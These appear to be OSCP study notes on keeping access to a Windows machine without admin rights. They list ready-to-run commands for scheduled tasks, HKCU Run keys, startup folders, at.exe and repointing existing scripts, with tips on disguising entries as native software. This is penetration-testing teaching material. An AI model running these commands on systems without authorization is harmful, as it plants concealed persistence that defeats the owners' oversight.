
> OSCP notes — Windows post-exploitation persistence

User-level persistence techniques **don't require admin privileges**, and most execute **on user log in**. You rename the example trigger (`OfficeUpdater`) to something that blends into the target.

> [!note] General pattern Upload your binary → register it with one of the mechanisms below → it runs on login (or on schedule). Swap `OfficeUpdater` / `<FILE_PATH>` for values that look native to the host.

---

## Scheduled Task Persistence

> Upload binary and add a scheduled task pointing at it. Rename `OfficeUpdater` to blend in. MITRE: **T1053.005**

|Action|Command|
|---|---|
|Add user task, runs 9:00 AM daily|`schtasks /Create /F /SC DAILY /ST 09:00 /TN OfficeUpdater /TR <FILE_PATH>`|
|Query task (verbose)|`schtasks /query /tn OfficeUpdater /fo list /v`|
|Delete task|`schtasks /delete /tn OfficeUpdater /f`|

---

## Run Key Persistence

> Upload binary and add a Run key value pointing at it. Rename `OfficeUpdater` to blend in. MITRE: **T1547.001**

|Action|Command|
|---|---|
|Add key|`reg ADD HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /V OfficeUpdater /t REG_SZ /F /D "<FILE_PATH>"`|
|Query key|`reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`|
|Delete key|`reg delete HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /V OfficeUpdater`|

> [!tip] `HKCU` = no admin needed `HKCU` writes to the current user's hive, so it works as a basic user and fires on that user's next login. (`HKLM` equivalents exist but require admin.)

---

## Startup Directories

> Drop binary into a "startup" folder. **Every file in the folder runs on user login.** MITRE: **T1547.001**

|Scope / Path|Windows version|
|---|---|
|**All users:** `%SystemDrive%\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup`  <br>**Specific user:** `%SystemDrive%\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`|NT 6.1 / 6.0, Win 10, Win 11|
|`%SystemDrive%\Documents and Settings\All Users\Start Menu\Programs\Startup`|NT 5.2, 5.1, 5.0|
|`%SystemDrive%\wmiOWS\Start Menu\Programs\Startup`|Windows 9x|
|`%SystemDrive%\WINNT\Profiles\All Users\Start Menu\Programs\Startup`|NT 4.0, 3.51, 3.50|

> [!info] The per-user path (`...\AppData\Roaming\...`) is the one you'll use on modern targets — writable without admin. The "All users" path needs write access to `ProgramData` (usually admin).

---

## AT.EXE Schedule (Windows XP / legacy)

> MITRE: **T1053.002**

|Action|Command|
|---|---|
|Schedule task|`at HH:MM <FILE_PATH> [ARGS]`|
|Delete task|`at <TASK_ID> /delete`|

> [!warning] Legacy only `at.exe` is deprecated and removed/neutered on modern Windows (Vista+ pushes you to `schtasks`). Expect it only on very old targets.

---

## Poisoning Existing Scripts

Enumerate the persistence mechanisms above looking for **existing** persistence built on script files (`.bat`, `.ps1`, etc.). If a basic user can modify one, it can be repointed to launch an uploaded payload.

> [!caution] Blast radius If the script lives on a **file server**, it may be executed by many users — understand scope before touching it. (On an engagement this is a rules-of-engagement issue; in the lab it just means noisy/unexpected execution.)

---

## Quick reference

```cmd
:: scheduled task
schtasks /Create /F /SC DAILY /ST 09:00 /TN OfficeUpdater /TR <FILE_PATH>
schtasks /query  /tn OfficeUpdater /fo list /v
schtasks /delete /tn OfficeUpdater /f

:: run key (HKCU = no admin)
reg ADD    HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /V OfficeUpdater /t REG_SZ /F /D "<FILE_PATH>"
reg query  HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg delete HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /V OfficeUpdater

:: startup folder (per-user, modern)
%SystemDrive%\Users\<USERNAME>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup

:: legacy
at HH:MM <FILE_PATH> [ARGS]
at <TASK_ID> /delete
```